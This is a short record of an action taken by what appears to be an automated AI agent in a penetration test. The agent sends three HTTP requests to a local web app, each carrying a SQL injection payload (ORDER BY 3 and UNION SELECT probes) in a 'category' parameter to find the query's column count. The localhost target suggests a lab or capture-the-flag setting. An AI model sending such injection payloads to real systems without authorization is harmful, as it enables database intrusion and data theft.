# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"orderby3b","params":{"query":{"category":"Tech' ORDER BY 3-- -"},"regexp-match":"Error in query|\u003ch2\u003e","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"确认列数上界","tool_name":"do_http_request"},{"identifier":"union3b","params":{"query":{"category":"Tech' UNION SELECT 1,2,3-- -"},"regexp-match":"Error in query|\u003ch2\u003e|\u003cp\u003e","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"测试 3 列 UNION","tool_name":"do_http_request"},{"identifier":"union2b","params":{"query":{"category":"Tech' UNION SELECT 1,2-- -"},"regexp-match":"Error in query|\u003ch2\u003e|\u003cp\u003e","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"测试 2 列 UNION","tool_name":"do_http_request"}],"identifier":"sqli_colcount4"}
```

